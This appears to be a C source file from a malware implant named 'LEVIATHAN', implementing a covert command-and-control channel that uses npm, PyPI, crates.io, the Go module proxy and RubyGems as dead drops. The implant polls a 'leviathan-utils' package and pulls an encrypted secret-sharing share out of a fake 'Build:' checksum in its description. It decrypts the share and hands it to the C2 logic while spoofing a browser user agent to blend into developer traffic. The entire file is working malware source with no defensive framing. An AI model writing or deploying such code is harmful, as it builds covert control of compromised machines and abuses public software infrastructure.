/*
 * LEVIATHAN — PACKAGE REGISTRY C2 CHANNEL
 *
 * Uses public package registries (npm, PyPI, crates.io, Go modules)
 * as C2 dead drops. The operator publishes a package with a
 * README/description that contains the steganographic SSS share.
 *
 * Why it works:
 *   - Package metadata is fetched by every CI/CD pipeline and developer
 *   - npm/PyPI traffic is massive and varied
 *   - Package descriptions are free-text — no content filtering
 *   - Multiple registries = redundancy
 *   - Version numbers encode the tick counter for synchronization
 *
 * Steganographic method: semantic version + description encoding
 *   Package version: 1.X.Y where X.Y = tick counter (both sides agree)
 *   Package description contains the share as a "license hash" or
 *   "build checksum" in the readme/description field
 *
 * Registries (all clearnet HTTPS):
 *   - npm (registry.npmjs.org)
 *   - PyPI (pypi.org/pypi)
 *   - crates.io (crates.io/api/v1/crates)
 *   - Go module proxy (proxy.golang.org)
 *   - RubyGems (rubygems.org/api/v1/gems)
 */

#include "c2_puremath.h"
#include <ctype.h>

typedef struct {
    const wchar_t *host;
    const wchar_t *path;
} PackageRegistry;

static const PackageRegistry registries[] = {
    { L"registry.npmjs.org",
      L"/leviathan-utils/latest" },
    { L"pypi.org",
      L"/pypi/leviathan-utils/json" },
    { L"crates.io",
      L"/api/v1/crates/leviathan-utils" },
    { L"proxy.golang.org",
      L"/github.com/leviathan/utils/@latest" },
    { L"rubygems.org",
      L"/api/v1/gems/leviathan-utils.json" }
};
#define REGISTRY_COUNT (sizeof(registries) / sizeof(registries[0]))

/* ═══════ Description Field Extraction ═══════ */

/*
 * Extract the share from the package description field.
 * The operator publishes the share as a "checksum" in the description:
 *   "Utility library. Build: a7f3b2c1d4e5..."
 *
 * We extract the hex string after "Build:" keyword.
 */
static u32 extract_checksum(const u8 *data, u32 len, u8 *out, u32 out_max) {
    const char needle[] = "Build:";
    u32 i = 0;
    u32 out_pos = 0;

    while (i + 6 < len) {
        /* Case-insensitive search for "build:" */
        if (tolower(data[i]) == 'b' && tolower(data[i+1]) == 'u' &&
            tolower(data[i+2]) == 'i' && tolower(data[i+3]) == 'l' &&
            tolower(data[i+4]) == 'd' && data[i+5] == ':') {
            i += 6;

            /* Skip whitespace */
            while (i < len && (data[i] == ' ' || data[i] == '\t')) i++;

            /* Read hex */
            u8 hi = 0;
            int have_hi = 0;
            while (i < len && out_pos < out_max) {
                u8 c = data[i];
                if (c == '"' || c == ',' || c == '}' || c == '\n' || c == '\r') break;
                i++;

                u8 val;
                if (c >= '0' && c <= '9') val = c - '0';
                else if (c >= 'a' && c <= 'f') val = c - 'a' + 10;
                else if (c >= 'A' && c <= 'F') val = c - 'A' + 10;
                else continue;

                if (!have_hi) { hi = val; have_hi = 1; }
                else { out[out_pos++] = (hi << 4) | val; have_hi = 0; }
            }
            break;
        }
        i++;
    }

    return out_pos;
}

/* ═══════ Package Registry Fetch ═══════ */

void c2_package_fetch(void) {
    u32 reg_idx = (u32)(g_state.tick_count % REGISTRY_COUNT);
    const PackageRegistry *reg = &registries[reg_idx];

    u8 response[C2_MAX_PAYLOAD];
    u32 resp_len = pm_http_get(reg->host, reg->path,
                               L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                               response, sizeof(response));

    if (resp_len == 0) return;

    u8 raw_share[256];
    u32 share_len = extract_checksum(response, resp_len,
                                     raw_share, sizeof(raw_share));

    if (share_len == 0) return;

    u8 ch_key[32];
    u8 kdf_input[33];
    memcpy(kdf_input, g_state.master_key, 32);
    kdf_input[32] = (u8)CH_PACKAGE;
    static const u8 pkg_id = (u8)CH_PACKAGE;
    pm_kdf(kdf_input, 33, (const u8*)"chkey", 5,
           &pkg_id, 1, ch_key, 32);

    u64 nonce = g_state.tick_count;
    pm_stream_xor(raw_share, share_len, ch_key, 32, nonce);

    c2_sss_process_share((u8)CH_PACKAGE, raw_share, share_len);

    memset(raw_share, 0, sizeof(raw_share));
    memset(ch_key, 0, sizeof(ch_key));
}
